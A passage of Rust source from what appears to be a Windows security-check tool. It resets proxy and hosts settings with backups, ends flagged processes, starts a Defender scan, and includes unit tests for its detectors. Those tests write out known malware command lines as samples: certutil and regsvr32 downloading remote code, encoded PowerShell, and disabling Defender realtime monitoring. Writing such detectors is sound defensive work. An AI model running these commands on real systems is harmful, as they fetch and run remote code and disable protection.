    Ok(format!(
        "Proxy settings were reset. The previous values are saved at {}.",
        backup.display()
    ))
}

/// Replaces the hosts file with a plain localhost-only file, after a backup.
pub fn reset_hosts() -> Result<String, String> {
    let path = PathBuf::from(r"C:\Windows\System32\drivers\etc\hosts");
    let backup_dir = util::backup_dir();
    fs::create_dir_all(&backup_dir).map_err(|e| e.to_string())?;
    let backup = backup_dir.join(format!("hosts_{}.bak", util::timestamp_compact()));
    if path.exists() {
        fs::copy(&path, &backup).map_err(|e| format!("Could not back up the hosts file: {e}"))?;
    }
    let contents = "# Clovaya reset this file. A copy of the previous contents is in the Clovaya \
                    backup folder.\r\n127.0.0.1 localhost\r\n::1 localhost\r\n";
    fs::write(&path, contents).map_err(|e| {
        format!("Could not write the hosts file (administrator rights required?): {e}")
    })?;
    Ok(format!(
        "The hosts file was reset. The previous contents are saved at {}.",
        backup.display()
    ))
}

/// Ends a process that the scan flagged.
pub fn stop_process(pid: u32) -> Result<String, String> {
    let output = Command::new("taskkill.exe")
        .args(["/PID", &pid.to_string(), "/F"])
        .output()
        .map_err(|e| format!("Could not run taskkill: {e}"))?;
    if output.status.success() {
        Ok(format!("Process {pid} was ended."))
    } else {
        Err(String::from_utf8_lossy(&output.stderr).trim().to_string())
    }
}

/// Opens Windows Security so the user can act on a Defender detection.
pub fn open_defender() -> Result<(), String> {
    util::open_url("ms-settings:windowsdefender")
}

/// Starts Microsoft's own quick scan. The scan runs in Windows Security.
pub fn start_defender_scan() -> Result<String, String> {
    let mut child = Command::new("powershell.exe")
        .args([
            "-NoLogo",
            "-NoProfile",
            "-NonInteractive",
            "-Command",
            "Start-MpScan -ScanType QuickScan",
        ])
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .spawn()
        .map_err(|e| format!("Could not start the Defender scan: {e}"))?;
    let pid = child.id();
    std::thread::spawn(move || {
        let _ = child.wait();
    });
    Ok(format!(
        "A Microsoft Defender quick scan was started (process {pid}). It runs in Windows Security \
         and may take a while."
    ))
}

// ---------------------------------------------------------------------------
// Helpers
// ---------------------------------------------------------------------------

fn ps_json(script: &str) -> Option<serde_json::Value> {
    let output = util::run_powershell(script).ok()?;
    let trimmed = output.trim();
    if trimmed.is_empty() {
        return None;
    }
    serde_json::from_str(trimmed).ok()
}

/// PowerShell returns a bare object for one result and an array for many.
fn as_array(value: &serde_json::Value) -> Vec<serde_json::Value> {
    match value {
        serde_json::Value::Array(items) => items.clone(),
        serde_json::Value::Null => Vec::new(),
        other => vec![other.clone()],
    }
}

/// Counts of what the scan looked at, for the interface summary.
pub fn scan_counts(report: &SecurityReport) -> BTreeMap<&'static str, usize> {
    let mut map = BTreeMap::new();
    map.insert("findings", report.findings.len());
    map.insert("checks", report.checks.len());
    map
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn staging_folders_are_recognised() {
        assert!(is_staging_path(r"C:\Users\me\AppData\Local\Temp\a.exe"));
        assert!(is_staging_path(r"C:\Windows\Temp\b.exe"));
        assert!(is_staging_path(r"C:\Users\me\Downloads\setup.exe"));
        assert!(is_staging_path(r"C:\Users\Public\payload.exe"));
        assert!(!is_staging_path(r"C:\Program Files\Thing\thing.exe"));
        assert!(!is_staging_path(r"C:\Windows\System32\notepad.exe"));
        // Ordinary per-user applications are not staging areas.
        assert!(!is_staging_path(
            r"C:\Users\me\AppData\Local\Microsoft\OneDrive\OneDrive.exe"
        ));
    }

    #[test]
    fn script_files_are_recognised() {
        assert!(is_script_file(r"C:\Users\me\AppData\Roaming\thing\run.ps1"));
        assert!(is_script_file(r"C:\Users\me\AppData\Roaming\thing\run.cmd"));
        assert!(!is_script_file(
            r"C:\Users\me\AppData\Local\Thing\thing.exe"
        ));
        assert!(!is_script_file(
            r"C:\Users\me\AppData\Local\Thing\thing.dll"
        ));
    }

    #[test]
    fn profile_application_folders_are_recognised() {
        assert!(is_profile_app_path(
            r"C:\Users\me\AppData\Local\Thing\thing.exe"
        ));
        assert!(is_profile_app_path(r"C:\ProgramData\Thing\thing.exe"));
        assert!(!is_profile_app_path(r"C:\Program Files\Thing\thing.exe"));
    }

    #[test]
    fn executable_is_extracted_from_quoted_and_bare_commands() {
        assert_eq!(
            executable_from_command(r#""C:\Program Files\A\a.exe" --run"#),
            Some(r"C:\Program Files\A\a.exe".to_string())
        );
        assert_eq!(
            executable_from_command(r"C:\Windows\System32\svchost.exe -k netsvcs"),
            Some(r"C:\Windows\System32\svchost.exe".to_string())
        );
        assert_eq!(executable_from_command("   "), None);
    }

    #[test]
    fn known_malware_command_shapes_are_flagged() {
        assert!(suspicious_command("powershell -enc ZQBjAGgAbwA=").is_some());
        assert!(suspicious_command("certutil -urlcache -f http://x/y.exe y.exe").is_some());
        assert!(suspicious_command("regsvr32 /i:https://x/y.sct scrobj.dll").is_some());
        assert!(
            suspicious_command(
                "powershell -w hidden -c Set-MpPreference -DisableRealtimeMonitoring"
            )
            .is_some()
        );
        assert!(suspicious_command(r#"C:\Windows\System32\notepad.exe C:\notes.txt"#).is_none());
    }

    #[test]
    fn public_addresses_are_separated_from_local_ones() {
        assert!(is_public_ipv4("8.8.8.8"));
        assert!(is_public_ipv4("203.0.113.10"));
        assert!(!is_public_ipv4("127.0.0.1"));
        assert!(!is_public_ipv4("192.168.1.10"));
        assert!(!is_public_ipv4("10.0.0.5"));
        assert!(!is_public_ipv4("172.16.4.4"));
        assert!(!is_public_ipv4("169.254.1.1"));
        assert!(!is_public_ipv4("224.0.0.1"));
        assert!(!is_public_ipv4("not-an-ip"));
    }

    #[test]
    fn double_extensions_are_detected_but_plain_names_are_not() {
        assert!(has_double_extension("invoice.pdf.exe"));
        assert!(has_double_extension("photo.jpg.scr"));
        assert!(!has_double_extension("setup.exe"));
        assert!(!has_double_extension("report.pdf"));
        assert!(!has_double_extension("Setup v1.2.exe"));
    }

    #[test]
    fn unusual_ports_are_listed() {
        assert!(is_unusual_port(4444));
        assert!(is_unusual_port(31337));
        assert!(!is_unusual_port(443));
        assert!(!is_unusual_port(80));
    }

    #[test]
    fn netstat_endpoints_are_split() {
        let (host, port) = split_endpoint("10.0.0.2:445").unwrap();
        assert_eq!(host, "10.0.0.2");
        assert_eq!(port, 445);
    }
}
